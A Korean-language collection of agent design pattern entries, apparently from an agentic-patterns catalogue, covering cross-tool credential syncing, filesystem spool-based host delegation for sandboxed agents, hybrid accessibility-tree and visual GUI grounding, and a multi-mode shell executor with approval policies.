사용자는 CLI(Claude Code, Codex CLI), 웹 포털, 로컬 개발 환경 등 여러 도구에서 AI API 자격 증명을 관리함. 도구마다 자격 증명을 다시 입력하면 번거롭고, OAuth refresh token 만료로 인한 오래된 토큰, 한 도구의 변경이 다른 도구에 전달되지 않는 불일치, 정적 토큰만 쓰는 도구의 만료 문제가 생김. agent에는 보안(평문 저장 금지, 올바른 만료 처리)을 지키면서 인증 부담을 줄이는 자동 동기화가 필요함.

### Solution

신선도 추적, 유형 인식 우선순위, 저장된 소유권을 갖춘 자격 증명 동기화 구조. 외부 도구 저장소(keychain, 설정 파일)에서 자격 증명을 읽어 agent 저장소로 동기화하고, 외부 스냅샷이 기존 profile을 대체할 수 있는 조건을 엄격히 정함. 각 소스별 reader가 있고, sync owner는 자신이 맡은 provider ID만 갱신함(OpenClaw에서는 MiniMax CLI 전담, 나머지는 provider plugin 담당). 외부 스냅샷은 refresh fence를 해제할 수 없어 오래된 일회용 refresh token 재사용을 막음. OAuth를 token-only보다 우선하고 절대 다운그레이드하지 않으며, 값 비교로 중복 profile을 막음. 외부 읽기는 EXTERNAL_CLI_SYNC_TTL_MS(15분)로 캐시하고, 각 소스는 minimax-cli 같은 고정 profile ID에 매핑함.

### When to use

- 사용자가 다른 CLI나 도구로 같은 provider에 이미 로그인한 경우
- 오래되거나 만료된 토큰이 세션 중 인증 실패를 일으키는 경우
- 도구 사이에서 자격 증명이 서로 어긋나는 경우

### Avoid when

- OS keychain에 접근할 수 없는 headless 환경
- agent가 해당 provider의 자격 증명을 가진 유일한 도구인 경우
- 정책상 다른 도구가 소유한 자격 증명을 읽을 수 없는 경우

### Trade-offs: Pros

- 마찰 감소: provider마다 한 번만 인증하면 모든 도구가 이점을 얻음
- 선제적 갱신: 만료 임박 감지로 세션 중 인증 실패를 막음
- 유형 업그레이드: 도구가 token-only에서 OAuth로 바뀌면 자동으로 OAuth를 채택함
- 중복 제거: 불필요한 profile로 저장소가 어지러워지지 않음

### Trade-offs: Cons

- keychain 의존: OS keychain 접근이 필요하며 headless 환경에서 실패할 수 있음
- 플랫폼 차이: Windows, macOS, Linux의 keychain API가 달라 추상화가 필요함
- 권한 요구: keychain 읽기에 사용자 허가나 높은 권한이 필요할 수 있음
- 동기화 지연: 캐시(~15분 TTL) 때문에 새 자격 증명이 바로 반영되지 않을 수 있음
- 보안(blast radius): 원본 자격 증명을 agent 프로세스가 읽을 수 있는 저장소로 복사해 노출이 늘어남. 신뢰할 수 없는 입력을 읽는 agent는 Local-First Credential Broker나 Credential-Free Outbox 패턴이 더 적합함

### How to use it

1. **자격 증명 소스 파악**: 같은 제공자(Anthropic, OpenAI 등)의 자격 증명을 저장하는 외부 도구를 정리해요.
2. **자격 증명 리더 구현**: 소스마다 보안 저장소(keychain, config 파일)에서 자격 증명을 읽는 함수를 작성해요.
3. **프로필 ID 정의**: 외부 소스마다 고정 ID를 지정해요(예: `minimax-cli`, 제공자 플러그인마다 프로필 하나).
4. **시작 시와 타이머로 동기화**: 에이전트가 시작할 때와 주기적으로(예: 1시간마다) 동기화를 실행해요. 이렇게 하면 만료가 가까운 자격 증명을 새로 고쳐요.
5. **업그레이드 경로 처리**: 토큰만 있는 프로필에서 OAuth를 쓸 수 있게 되면, 자동으로 업그레이드해요.
6. **중복 감지**: 새 프로필을 만들기 전에, 같은 자격 증명 값을 가진 기존 프로필이 있는지 확인해요.

**피해야 할 함정:**

- **과도한 keychain 읽기**: 외부 읽기 결과를 캐시해요(~15분). 이렇게 하면 OS 보안 확인 창이 너무 자주 뜨지 않아요.
- **만료 처리 누락**: 일부 자격 증명에는 만료 정보가 없어요(Codex CLI auth 기록). 보수적인 대체 기간을 써요. OpenClaw는 가져온 Codex 자격 증명에 1시간 대체 기간을 줘요.
- **OAuth 다운그레이드 위험**: OAuth 자격 증명을 토큰만 있는 자격 증명으로 바꾸지 마요. 바꾸면 자동 갱신 기능을 잃어요.
- **경쟁 상태**: 여러 동기화가 동시에 실행되면 자격 증명을 덮어쓸 수 있어요. 지수 백오프와 함께 파일 잠금을 써요.

### References

- [OpenClaw external-cli-sync.ts](https://github.com/openclaw/openclaw/blob/main/src/agents/auth-profiles/external-cli-sync.ts) - MiniMax CLI 부트스트랩과 저장된 소유권
- [OpenClaw CLI credential readers](https://github.com/openclaw/openclaw/blob/main/src/agents/cli-credentials.ts) - Codex, MiniMax, Gemini 리더
- [OpenClaw credential types](https://github.com/openclaw/openclaw/blob/main/src/agents/auth-profiles/types.ts) - 타입 정의
- RFC 6749: [OAuth 2.0 Authorization Framework](https://datatracker.ietf.org/doc/html/rfc6749) - refresh token의 의미
- RFC 9700: [OAuth 2.0 Security Best Current Practice](https://datatracker.ietf.org/doc/html/rfc9700) - 토큰 저장, 만료, 보호에 관한 지침
- 관련 패턴: 자격 증명 보안 패턴은 [PII Tokenization](https://app.notion.com/patterns/pii-tokenization)을 참고해요
- 대조되는 대안: [Local-First Credential Broker](https://local-first-credential-broker.md/) - 네트워크 계층에서 자격 증명을 주입해요. 그래서 에이전트는 원본 비밀 값을 갖지 않아요
- 대조되는 대안: [Credential-Free Outbox](https://credential-free-outbox.md/) - 토큰을 가진 별도 작업이 게시해요. 그래서 에이전트는 게시할 수 있는 자격 증명을 갖지 않아요

---

## Filesystem-Mediated Host Delegation

`filesystem-mediated-host-delegation` · [View Original →](https://agentic-patterns.com/patterns/filesystem-mediated-host-delegation/)

> 샌드박스 agent가 공유 spool 디렉터리에 요청 파일을 쓰면, 호스트 daemon이 whitelist 기준으로 실행하고 agent가 idempotent 결과를 polling하는 방식

### Diagrams & Code

```javascript
// sandbox side — never blocks on the host
key = stable_idempotency_key(op, args, caller_intent)
atomic_write(queue/key, signed_request(op, typed_args, timeout, key))
...                                  // sandbox may be suspended here
result = read(results/key)           // returns pending | running | done | uncertain

// host side — atomic rename lets only one worker claim a request
for request in claim_by_rename(queue/, running/):
    verify_signature_schema_and_permissions(request)
    key = request.idempotency_key
    if exists(results/key):
        continue                              // replay the durable result
    ledger.record(key, "running")
    result = execute_allowlisted_operation(request, idempotency_key=key)
    atomic_write(results/key, result)
    ledger.record(key, "done")

// after a crash, never blindly repeat an operation with uncertain outcome
for key in ledger.entries("running"):
    if downstream_can_lookup_or_deduplicate(key):
        reconcile_and_publish(key)
    else:
        ledger.record(key, "uncertain")       // require human reconciliation
```

```mermaid
graph LR
    A[Sandboxed agent] -->|writes request| Q[queue/]
    Q --> D[Host daemon]
    D -->|executes on real machine| H[Toolchain / git / Docker]
    D -->|writes outcome| R[results/]
    R -->|polled when alive| A
```

### Problem

컨테이너, 호스팅 런타임, 클라우드 워크스페이스 같은 샌드박스 안의 agent는 개발자의 실제 머신과 의도적으로 분리됨. 이 격리는 안전에 맞지만, 툴체인, 로컬 파일시스템, git 자격 증명, Docker daemon 같은 가장 가치 있는 작업 대상에 닿을 수 없게 함. 호스트 포트 열기, 동기 연결 유지, 재연결 시 재호출 같은 쉬운 해결책은 보안 노출, 작업 고아화, 배포나 마이그레이션 중복 실행 문제를 만듦. 근본 원인은 짧게 사는 샌드박스와 오래 사는 호스트의 수명 차이이며, 양쪽이 끝까지 살아 있다고 가정하는 방식은 작업을 잃음.

### Solution

연결 대신 양쪽이 볼 수 있는 공유 디렉터리(bind mount, 동기화 폴더, 마운트 볼륨)로 결합을 옮김. 디렉터리는 queue/(샌드박스가 쓰는 요청), results/(호스트가 쓰는 결과), inbox/(호스트 → 샌드박스 메시지)로 구성. 호스트 daemon은 queue/를 감시하고, 허용된 작업 whitelist 기준으로 실행한 뒤 task id 키로 results/에 결과를 씀. 샌드박스는 요청을 쓰고 id를 즉시 받은 뒤, 살아 있을 때 그 id를 polling함. 핵심 속성은 네트워크 listener 없음, 영속 저장소를 통한 내구성 있는 분리, idempotency와 재조정을 통한 안전한 재시도이며, 이 디렉터리도 inbound 제어 채널이므로 네트워크 API처럼 보호해야 함. polling은 부작용 없는 순수 읽기여야 하며, 같은 벤더 플랫폼이면 Claude Code Remote Control 같은 자체 대안도 고려 대상.

### When to use

- 샌드박스 또는 클라우드 agent가 특정 호스트 머신에서 빌드, 테스트, 실행을 해야 하는 경우
- 호스트 작업이 샌드박스의 요청 timeout이나 수명보다 오래 걸리는 경우
- 개발자 머신에 inbound 포트를 여는 것이 허용되지 않는 경우

### Avoid when

- polling 지연이 너무 느린 빠른 대화형 루프
- 샌드박스가 호스트와 마운트 디렉터리를 공유할 수 없는 경우
- 요청 인증과 엄격한 권한으로 디렉터리를 보호할 수 없는 경우

### Trade-offs: Pros

- 영속 spool에서 샌드박스 일시 중단과 호출자 종료에도 유지되며, 내구성 있는 ledger와 복구가 있으면 호스트 재시작에도 유지
- inbound 포트, 터널, NAT 통과 불필요
- 프로토콜이 읽을 수 있는 파일이라 디버깅과 감사가 쉬움
- 완료된 작업은 안전하게 재생하고, 불확실한 작업은 재조정

### Trade-offs: Cons

- polling 지연이 있어 빠른 대화형 루프에 부적합
- 공유 마운트가 필요하지만 모든 샌드박스가 제공하지는 않음
- daemon이 실제 실행 권한을 가지므로 whitelist와 권한 범위가 보안 경계가 됨
- 공유 디렉터리는 inbound 제어 표면이라 요청 인증, 제한적 권한, 경로 안전 검사가 필요
- 동시 작성자는 atomic rename 규율이 없으면 결과가 섞임
- 외부 효과의 exactly-once 실행에는 downstream 중복 제거나 재조정이 필요하며, 파일시스템만으로는 보장 불가
- spool 디렉터리가 커지므로 정리 필요

### How to use it

**에이전트와 작업이 서로 다른 신뢰 영역이나 수명 영역에 있고**, 작업이 특정 하드웨어에서 실행되어야 할 때 이 패턴을 써요.

- 로컬에서 무언가를 빌드, 테스트, 실행해야 하는 클라우드 에이전트나 샌드박스 에이전트
- 런타임은 짧은 요청 timeout을 강제하지만, 작업은 그렇지 않은 에이전트
- 개발자 머신에 inbound 포트를 여는 것이 허용되지 않는 모든 경우

전제 조건: 양쪽이 모두 접근할 수 있는 영구 디렉터리, 원자적 파일 쓰기(임시 이름으로 쓰고, flush한 다음, rename), 내구성 있는 idempotency 원장, 그리고 고정된 작업과 타입이 정해진 인자를 정의하는 호스트의 whitelist가 필요해요.

각 요청을 서명이나 MAC으로 인증해요. 제한적인 소유권과 권한을 강제하고, symlink와 path traversal을 거부하고, daemon을 최소 권한으로 실행하고, claim, 실행, 결과를 감사(audit)해요. idempotency key를 받을 수 없거나 이전 상태를 보고할 수 없는 작업이면, 자동으로 재시도하지 말고 사람이 맞춰 볼 수 있도록 `uncertain` 결과를 드러내요.

호스트가 실제 명령을 실행하므로, 전송 방식에 작업별 안전 범위를 함께 붙여요. 지출 상한, 권한 범위(읽기 전용 대 변경 가능), 그리고 실행 전 선택적인 사람의 계획 승인이 여기에 들어가요. 전송 방식은 내구성을 줘요. 그 자체로는 안전성을 주지 않아요.

### Evidence

- **근거 등급:** `medium`
- **가장 중요한 발견:**
  - 스풀 디렉터리는 오래 검증된 내구성 장치예요(Maildir, 메일 큐, CI 아티팩트 디렉터리). 이것을 에이전트 RPC에 쓰면, 새 프로토콜을 만들지 않고도 충돌 안전성을 얻어요.
  - 호출자의 수명과 작업의 수명을 분리하면, 호스트 쪽의 긴 작업이 살아남아요. 일반적으로 작업 큐가 동기 RPC보다 나은 이유도 같아요.
  - 클라우드에서 로컬로 위임하는 기능은 이제 주류 요구 사항이고, 제조사가 직접 지원해요. 이 제품들은 공유 스풀 디렉터리 대신 벤더가 관리하는 채널을 써요. 그래도 이 점은 필요성을 뒷받침해요.
- **확인되지 않음 / 불명확:** 이 방식을 터널 기반이나 소켓 기반 호스트 브리지와 비교한 공개 벤치마크는 없어요. 폴링 지연과 파일 시스템 감시 트리거의 차이는 구현마다 다르고, 여기서는 측정하지 않았어요.

### References

- [Maildir](https://cr.yp.to/proto/maildir.html): 이 패턴이 차용한, 충돌에 안전한 스풀 디렉터리의 대표 설계예요.
- [LangGraph — Human-in-the-Loop](https://langchain-ai.github.io/langgraph/concepts/human_in_the_loop/): 프로세스 수명을 넘어 오래 걸리는 작업을 멈추고 다시 이어가는 방법이에요.
- [cowork-to-code-bridge](https://github.com/abhinaykrupa/cowork-to-code-bridge): 동작하는 구현이에요. 이 패턴의 작성자가 관리해요.
- [Claude Code Remote Control](https://code.claude.com/docs/en/remote-control): Claude 세션을 위한 공식(first-party) 클라우드에서 로컬로의 위임 기능이에요.
- [Claude Code Routines](https://code.claude.com/docs/en/routines) 및 [desktop scheduled tasks](https://code.claude.com/docs/en/desktop-scheduled-tasks): 개발자의 대화형 세션 밖에서 작업을 실행하는, 벤더가 관리하는 대안이에요.

---

## Hybrid GUI & Visual Grounding

`hybrid-gui-visual-grounding` · [View Original →](https://agentic-patterns.com/patterns/hybrid-gui-visual-grounding/)

> 각 GUI 동작을 먼저 필터링한 accessibility tree에 grounding하고, tree가 보지 못하는 부분에만 번호 visual mark나 스케일한 좌표로 fallback하며, 다음 단계 전에 상태 diff로 각 동작의 효과를 확인하는 패턴

### Diagrams & Code

```mermaid
flowchart TD
    A["Next step and its target"] --> O["Observe: screenshot and accessibility tree"]
    O --> F["Filter the tree: role, name, text, box, stable id"]
    F --> Q{"Does the target have a usable node?"}
    Q -->|"yes"| L["Locator click or type by element id"]
    Q -->|"no"| M["Mark only the regions without a node"]
    M --> V["Vision model answers a mark id or coordinates"]
    V --> C["Map the id to a box, or scale the coordinates"]
    C --> L
    L --> D["Diff the state: URL, tree, or pixels"]
    D -->|"changed as expected"| N["Continue to the next step"]
    D -->|"no change or unexpected change"| O
```

```javascript
def act(step):
    obs = observe()                               # screenshot and raw tree
    nodes = filter_tree(obs.tree)                 # role, name, text, box, id
    node = nodes.find(step.target)

    if node is None:                              # fallback: vision
        marks = mark_regions(obs.shot, not_mapped_by(nodes))
        pick = vlm.choose(marks.image, marks.table)     # an id, or x and y
        point = (marks.box(pick.id).center if pick.id
                 else to_screen(pick.xy, obs.shot.size))  # scaled once
    else:
        point = None                              # the locator resolves it

    before = state_key(obs)
    dispatch(step, node, point)                   # locator when a node exists
    after = state_key(observe())
    if not changed_as_expected(step, before, after):
        return reground(step)                     # new observation, new grounding
    return node.id if node else None              # cacheable only with an id
```

### Problem

GUI를 조작하는 에이전트는 "Submit 버튼" 같은 대상을 올바른 위치의 입력 이벤트로 바꿔야 함. 구조화된 관찰(DOM 또는 accessibility tree)만 쓰면 canvas/WebGL, 라벨 없는 아이콘 버튼, 커스텀 메뉴, tree가 불완전한 네이티브 앱을 보지 못하고, 쿠키 배너 아래 버튼처럼 사용자가 닿을 수 없는 노드를 보며, 원본 tree는 "millions of tokens"에 이를 만큼 큼. 픽셀만 쓰면 모델이 정확한 좌표를 잘 못 만들고(GPT-4V는 "can hardly produce a sequence of accurate coordinates"), 스크린샷 해상도와 포인터 좌표 공간이 다르면 좌표가 어긋나며, 매 단계 이미지 토큰 비용과 오클릭으로 잘못된 상태를 실제로 믿는 문제가 생김.

### Solution

각 동작을 세 단계로 grounding하며, 각 단계는 앞 단계의 fallback이고 모든 동작은 확인으로 끝남. 1단계는 구조화된 기본 레이어로, accessibility tree나 interactive DOM을 읽어 role, name, text, 위치, 크기만 남기고 각 요소에 안정적인 ID와 bounding box를 부여하며, 모델이 ID를 고르면 코드가 이벤트를 받을 수 있을 때까지 기다리는 locator로 변환. 2단계는 visual overlay fallback(Set-of-Mark)으로, 대상에 쓸 수 있는 노드가 없거나 tree와 화면이 다르면 스크린샷을 찍고 tree가 매핑하지 못한 후보 영역에만 이미지 segmentation 박스로 번호를 그리며, 모델이 mark ID를 답하면 코드가 박스로 매핑하고 박스로 표현할 수 없는 동작(특정 지점으로 드래그, 셀 범위)은 좌표를 받아 스크린샷에서 화면 기준으로 스케일. 3단계는 동작 후 검증으로, 클릭·입력·스크롤 뒤 URL, tree 변화, 스크린샷 검사로 상태를 다시 읽고 기대대로 바뀐 경우에만 완료로 처리하며, 아니면 같은 클릭을 반복하지 않고 다시 관찰해 grounding. Mark는 기본이 아닌 fallback이며, OSWorld에서는 전체 데스크톱 화면의 mark가 많은 요소의 노이즈 때문으로 추정되는 이유로 GPT-4V 성공률을 낮춤.

### When to use

- 작업용 API 없이 에이전트가 픽셀과 입력 이벤트로 브라우저, 데스크톱, 네이티브 앱을 조작하는 경우
- 인터페이스 일부에 쓸 수 있는 accessibility 노드가 없는 경우: canvas, 지도, 게임, 커스텀으로 그린 메뉴
- 에이전트가 올바른 컨트롤을 골랐지만 아무 일도 없거나, 다른 요소가 덮은 컨트롤을 활성화하는 경우
- 스프레드시트처럼 화면이 촘촘해서 픽셀 좌표 클릭이 대상을 놓치는 경우

### Avoid when

- 작업에 안정적인 API나 CLI가 있는 경우: GUI 대신 그것을 사용
- 인터페이스가 완전한 accessibility tree를 제공하고 모델이 그 위에서 안정적으로 grounding하는 경우
- 인터페이스를 스크린샷으로 캡처할 수 없거나 accessibility tree를 읽을 수 없는 경우

### Trade-offs: Pros

- 대부분의 동작이 저렴하고 정확한 경로(ID와 locator)를 사용
- vision은 tree가 보지 못하는 곳에서만 실행되어 이미지 토큰 절약
- 실패한 동작을 여러 단계 뒤가 아닌 실패한 단계에서 발견
- vision이 tree가 노출하지 않는 부분을 보완하므로 부분적인 tree로도 동작 가능

### Trade-offs: Cons

- 두 관찰 경로와 검증 단계로 단일 경로보다 코드가 더 많이 필요
- mark를 그린 스크린샷은 이미지 토큰과 segmentation 또는 박스 단계가 필요
- 각 동작마다 확인용 관찰이 한 번 더 듦
- mark 판독은 모델에 따라 다르고, 촘촘한 화면의 mark는 정확도를 낮출 수 있음

### How to use it

1. **리셋할 수 있는 머신에서 agent를 실행해요.** 잘못 클릭하면 창이 열리고 파일이 바뀌어요. [Virtual Machine Operator Agent](https://virtual-machine-operator-agent.md/)는 agent에게 이런 일이 안전한 장소를 줘요.
2. **모델이 보기 전에 tree를 걸러요.** OSWorld는 각 요소의 tag, name, text, position, size만 남겨요. OSWorld에 따르면, 걸러낸 observation 하나도 약 90%의 경우에 6000 tokens의 context length가 필요해요.
3. **먼저 ID로 동작해요.** 동작하는 순간에 ID를 locator로 바꿔요. locator가 요소가 안정되고, 활성화되고, 동작 지점의 hit target이 될 때까지 기다리게 해요.
4. **mark를 많이 하지 말고 적게 해요.** tree가 grounding하지 못하는 영역에만 mark를 해요. 작은 영역의 mark를 먼저 놓고, 각 영역의 가장자리에서 떨어진 곳에 놓아요. 화면 내용에 없는 mark 문자 체계를 써요. 숫자가 가득한 화면에 숫자 mark를 쓰면 모델이 헷갈려요.
5. **좌표 변환은 한 번만 해요.** pointer의 해상도로 screenshot을 찍어요. 또는 두 해상도 사이에 알려진 비율 하나를 유지해요.
6. **각 동작을 확인해요.** 동작 전과 후에 state key를 읽어요. 값이 맞지 않으면, 다시 observe하고 grounding해요. 적은 횟수만 시도한 뒤 멈춰요.
7. **history를 text로 유지해요.** OSWorld에 따르면, text observation에서는 trajectory history가 많을수록 도움이 됐어요. screenshot만 쓸 때는 도움이 되지 않았어요.
8. **사용하는 모델로 평가해요.** OSWorld에서 tree와 mark의 효과는 "varies by models"(모델마다 달라요)예요. 그래서 두 경로를 믿기 전에 둘 다 측정해요.
9. **ID로 grounding한 것만 cache해요.** [Action Caching & Replay](https://action-caching-replay.md/)는 기록한 동작을 다시 실행해요. 기록에 안정된 ID가 있을 때만 replay가 안전해요.
10. **이웃 패턴과 조합해요.** [Visual AI Multimodal Integration](https://visual-ai-multimodal-integration.md/)은 vision 모델을 더해요. 이 패턴은 agent가 그 모델을 언제 쓸지 정해요. [Rendered UI Finish Gate](https://rendered-ui-finish-gate.md/)는 같은 생각을 agent가 만든 interface에 적용해요. 즉 source가 아니라 렌더링된 상태를 확인해요.

### Evidence

- **근거 등급:** `high` (통제된 환경에서 관찰 유형을 비교한 논문 2편과 실제 자동화 도구 1개가 근거예요. 세 단계 루프를 하나의 에이전트로 묶은 것은 종합한 내용이에요.)
- **가장 중요한 발견:**
  - Set-of-Mark: 분할 모델이 "이미지를 서로 다른 세밀도 수준의 영역으로 나누면(partition an image into regions at different levels of granularity)", "영숫자, 마스크, 박스(alphanumerics, masks, boxes)" 오버레이를 씌워요. 그러면 GPT-4V가 마크의 라벨로 구절을 그라운딩해요("오른쪽 노트북은 '9', 램프는 '12'"). 프롬프트에는 마크 목록이 없어요. 논문의 ablation에서 숫자와 마스크에 박스를 더하면 구절 그라운딩 성능을 "크게 높일 수 있어요(can improve the performance significantly)".
  - OSWorld는 입력 4가지를 비교해요: 접근성 트리, 스크린샷, 스크린샷과 트리, Set-of-Mark(필터링한 트리에서 만든 번호 박스, 모델은 인덱스로 답해요). 스크린샷만 쓴 에이전트의 성공률은 5.26%~5.80%, 접근성 트리를 쓴 에이전트는 2.37%~12.24%, 사람은 72.36%였어요.
  - OSWorld는 마크의 한계도 찾았어요. GPT-4V는 스크린샷과 a11y 트리를 바로 줄 때보다 성능이 떨어졌어요("a decline for GPT-4V in performance compared to directly providing the model with screenshots and a11y tree inputs"). 저자들은 데스크톱 화면의 많은 요소에서 오는 노이즈가 원인이라고 추측해요. 또 이렇게 덧붙여요: "일부 작업은 좌표 수준의 세밀한 조작이 필요하고, SoM 마크의 바운딩 박스로는 이를 모델링할 수 없어요(Some tasks also require detailed operation on coordinate-level, which cannot be modeled by the bounding box that SoM marks)."
  - OSWorld의 실패 샘플에서 가장 흔한 오류는 클릭 정확도예요: "샘플의 여러 설정에서 나온 실패 사례 550개 중 75% 넘게 마우스 클릭 부정확이 있어요(Among the 550 failed examples ... more than 75% exist mouse click inaccuracies)". 에이전트는 "코드 주석에 자세하고 정확한 단계를 계획했는데도 올바른 좌표를 클릭하지 못해요. 이는 계획 능력은 강하지만 실행 능력은 약하다는 뜻이에요(fails to click the correct coordinates despite planning detailed and accurate steps in their code comments, indicating strong planning but weak execution capabilities)".
  - Playwright는 에이전트에게 "요소의 역할, 이름, ref(element roles, names, and refs)"가 있는 구조화된 접근성 트리를 줘요. 또 Playwright는 "동작하기 전에 요소가 동작 가능해질 때까지 기다려요(waits for elements to be actionable before performing actions)". Playwright의 hit-target 검사는 동작 지점에서 "다른 요소(보통 오버레이)(some other element (usually an overlay))"가 클릭을 가로채는 경우를 찾아요.
- **검증 안 됨 / 불분명:** 선택적 마크와 동작별 검사가 있는 세 단계 루프를 실제 배포한 하나의 에이전트로 측정한 출처는 없어요. 성공률은 OSWorld가 2024년에 평가한 모델에서 나왔고, 현재 모델에 그대로 적용되지 않아요. 일부 모델은 마크를 읽지 못해요. 2023년의 오픈 모델 2개, LLaVA-1.5와 MiniGPT-v2는 "마크를 거의 해석하지 못해요(can hardly interpret the marks)".

### References

- [Set-of-Mark Prompting Unleashes Extraordinary Visual Grounding in GPT-4V](https://arxiv.org/abs/2310.11441) (Yang et al., 2023): 분할된 영역에 번호 마크를 붙여요. 그래서 grounding은 마크 하나를 고르는 일이 돼요.
- [OSWorld: Benchmarking Multimodal Agents for Open-Ended Tasks in Real Computer Environments](https://arxiv.org/abs/2404.07972) (Xie et al., 2024): accessibility-tree, screenshot, Set-of-Mark 입력을 비교해요. 실행 기반 평가를 써요.
- [Playwright](https://playwright.dev/): accessibility snapshot, locator, actionability check를 갖춘 브라우저 자동화 도구예요.
- 관련 패턴: [Semantic Context Filtering](https://semantic-context-filtering.md/) (모델이 보기 전에 tree를 걸러요), [Visual AI Multimodal Integration](https://visual-ai-multimodal-integration.md/) (마크가 붙은 screenshot을 읽는 vision 모델이에요), [Action Caching & Replay](https://action-caching-replay.md/) (ID로 grounding한 동작을 다시 실행해요), [Virtual Machine Operator Agent](https://virtual-machine-operator-agent.md/) (agent가 동작하는 곳이에요), [Rendered UI Finish Gate](https://rendered-ui-finish-gate.md/) (agent가 만든 인터페이스의 렌더링 상태를 확인해요)

---

## Intelligent Bash Tool Execution

`intelligent-bash-tool-execution` · [View Original →](https://agentic-patterns.com/patterns/intelligent-bash-tool-execution/)

> 에이전트의 shell 명령을 다중 모드 실행기로 실행함. 필요하면 PTY를 쓰고, 안 되면 direct exec로 fallback하며, 승인, background job, signal을 관리함.

### Diagrams & Code

```typescript
type ExecOptions = { command: string; workdir: string; env: Record<string, string>; usePty: boolean;
  timeoutSec: number; runInBackground?: boolean; maxOutput?: number };

async function runExecProcess(opts: ExecOptions): Promise<ExecProcessHandle> {
  let child: ChildProcess | null = null;
  let pty: PtyHandle | null = null;
  const warnings: string[] = [];
  const argv = [shell, opts.command];
  const base = { cwd: opts.workdir, env: opts.env };
  const noDetach = [{ label: "no-detach", options: { detached: false } }];
  if (opts.usePty) {
    try {
      const { spawn } = await import("@lydell/node-pty");              // TTY-required CLIs
      pty = spawn(shell, [opts.command], { ...base, cols: 120, rows: 30 });
    } catch (err) {
      // PTY unavailable; fall back to direct exec
      warnings.push(`PTY spawn failed (${err}); retrying without PTY.`);
      child = (await spawnWithFallback({ argv, options: base, fallbacks: noDetach })).child;
    }
  } else {
    // Direct exec without PTY
    child = (await spawnWithFallback({ argv, options: { ...base, detached: platform !== "win32" }, fallbacks: noDetach })).child;
  }
  // Register the session for tracking, then arm the timeout
  const session = { id: createSessionSlug(), command: opts.command, pid: child?.pid ?? pty?.pid,
                    aggregated: "", tail: "", exited: false };
  addSession(session);
  if (opts.timeoutSec > 0) {
    setTimeout(() => {
      if (!session.exited) killSession(session);  // SIGTERM then SIGKILL
    }, opts.timeoutSec * 1000);
  }
  return { session, promise /* resolves on exit */ };
}
```

```typescript
// A failed spawn is retried with each fallback in turn (platform differences)
async function spawnWithFallback(params: {
  argv: string[];
  options: ChildProcess.SpawnOptions;
  fallbacks: Array<{ label: string; options: Partial<ChildProcess.SpawnOptions> }>;
}): Promise<{ child: ChildProcess }> {
  try {
    return { child: spawn(...params.argv, params.options) };
  } catch (err) {
    for (const fallback of params.fallbacks) {
      try {
        const merged = { ...params.options, ...fallback.options };
        logWarn(`spawn failed (${err}); retrying with ${fallback.label}.`);
        return { child: spawn(...params.argv, merged) };
      } catch {
        continue;
      }
    }
    throw err;
  }
}
```

```typescript
// Evaluate the command against the policy, ask when required, only then execute
async function executeWithApproval(params: {
  command: string;
  security: "deny" | "allowlist" | "full";
  ask: "off" | "on-miss" | "always";
  agentId: string;
}): Promise<ExecResult> {
  const approvals = resolveExecApprovals(params.agentId, { security: params.security, ask: params.ask });
  const allowlistEval = evaluateShellAllowlist({
    command: params.command,
    allowlist: approvals.allowlist,
    safeBins: approvals.safeBins,
  });
  const requiresAsk = requiresExecApproval({
    ask: params.ask,
    security: params.security,
    analysisOk: allowlistEval.analysisOk,
    allowlistSatisfied: allowlistEval.allowlistSatisfied,
  });
  if (requiresAsk) {
    // Request approval via the gateway and wait for the decision
    const approvalId = crypto.randomUUID();
    const decision = await requestApproval(approvalId, params.command);
    if (decision === "deny") throw new Error("exec denied: user rejected");
  }
  return runExecProcess(params);
}
```

```typescript
function killSession(session: ProcessSession) {
  if (session.child) {
    session.child.kill("SIGTERM");
    // Fallback to SIGKILL after grace period
    setTimeout(() => {
      if (!session.exited) {
        session.child?.kill("SIGKILL");
        markExited(session, null, "SIGKILL", "failed");
      }
    }, 1000);
  }
}
```

### Problem

에이전트에서 명령을 안전하고 안정적으로 실행하는 일은 복잡하고 오류가 잦음. TTY가 필요한 CLI는 direct exec에서 실패하고, Linux와 macOS는 detached process와 signal 처리가 다름. 임의 명령 실행에는 승인 흐름과 elevated mode 감지가 필요하고, 장시간 process는 추적, 출력 수집, 정리가 필요함. 따라서 보안과 안정성을 지키면서 명령 요구에 맞추는 다중 모드 실행 전략이 필요함.

### Solution

명령 요구와 runtime 능력에 따라 direct exec와 PTY 중 자동으로 고르는 다중 모드 실행을 씀. TTY가 필요한 명령은 node-pty로 PTY를 띄우고, PTY spawn이 실패하면 경고와 함께 direct exec로 fallback함. macOS는 올바른 signal 전달을 위해 detached process가 필요하고, Linux는 두 모드를 모두 처리함. deny, allowlist, full 승인 모드로 보안을 다루고, background process는 session ID, 출력 tail, 종료 알림으로 추적함. maxOutput 제한으로 메모리 고갈을 막고, timeout이나 abort 때 SIGTERM/SIGKILL을 child process에 전달함.

### When to use

- 에이전트가 TTY가 필요한 CLI나 대화형 도구를 실행함
- 에이전트가 추적과 정리가 필요한 장시간 background process를 시작함
- 명령 실행에 deny, allowlist, full 같은 승인 모드가 필요함

### Avoid when

- 에이전트가 단순한 비대화형 명령만 실행함
- 환경에서 native PTY 모듈을 설치하거나 컴파일할 수 없고 TTY 지원도 필요 없음

### Trade-offs: Pros

- TTY 지원: PTY 모드로 다른 방식에서는 실패하는 TTY 필요 도구를 실행함
- 점진적 저하: PTY를 못 쓰면 direct exec로 fallback함
- 보안 계층: deny, allowlist, full 모드로 유연한 보안 정책을 제공함
- Background 추적: process registry로 장시간 작업을 관리하고 정리함
- 플랫폼 인식: signal 전달의 macOS/Linux 차이를 처리함

### Trade-offs: Cons

- PTY 의존성: node-pty native 모듈이 필요하고 일부 환경에서 컴파일이 실패할 수 있음
- 복잡성: 다중 모드 실행으로 코드 복잡도와 테스트 범위가 늘어남
- 출력 버퍼링: 모든 출력을 메모리에 모으면 장시간 출력이 많은 process에서 RAM이 고갈될 수 있음
- Signal 한계: macOS의 detached process는 signal을 받지 못해 우회책이 필요함

### How to use it

1. **TTY 필요 여부 감지**: 명령이 TTY가 필요한 CLI(coding agent, 대화형 도구)인지 확인하고 `usePty: true`를 설정해요.
2. **PTY 실패 처리**: PTY spawn을 try-catch로 감싸고, 실패하면 적절한 경고와 함께 direct exec로 대체해요.
3. **보안 모드 설정**: 기본 보안 수준(`deny`, `allowlist`, `full`)과 승인 동작(`off`, `on-miss`, `always`)을 설정해요.
4. **백그라운드 프로세스 등록**: 추적, polling, 정리를 위해 세션을 registry에 추가해요.
